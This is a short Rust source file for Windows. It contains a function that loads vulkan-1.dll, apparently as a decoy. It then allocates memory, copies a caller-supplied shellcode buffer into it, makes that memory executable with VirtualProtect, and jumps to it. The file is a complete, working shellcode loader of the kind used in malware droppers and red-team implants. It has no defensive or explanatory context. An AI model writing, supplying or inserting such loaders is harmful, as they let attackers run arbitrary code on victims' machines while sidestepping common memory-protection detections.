use windows_sys::Win32::System::LibraryLoader::*;
use windows_sys::Win32::System::Memory::*;

#[allow(dead_code)]
pub fn execute(shellcode: &[u8]) -> bool {
    unsafe {
        let _vulkan = LoadLibraryA(b"vulkan-1.dll\0".as_ptr());
        let mem = VirtualAlloc(
            std::ptr::null(),
            shellcode.len(),
            MEM_COMMIT | MEM_RESERVE,
            PAGE_READWRITE,
        );
        if mem.is_null() {
            return false;
        }
        std::ptr::copy_nonoverlapping(
            shellcode.as_ptr(),
            mem as *mut u8,
            shellcode.len(),
        );
        let mut old = 0u32;
        VirtualProtect(mem, shellcode.len(), PAGE_EXECUTE_READ, &mut old);
        type ShellcodeFn = unsafe extern "system" fn() -> u32;
        let f: ShellcodeFn = std::mem::transmute(mem);
        f();
        true
    }
}
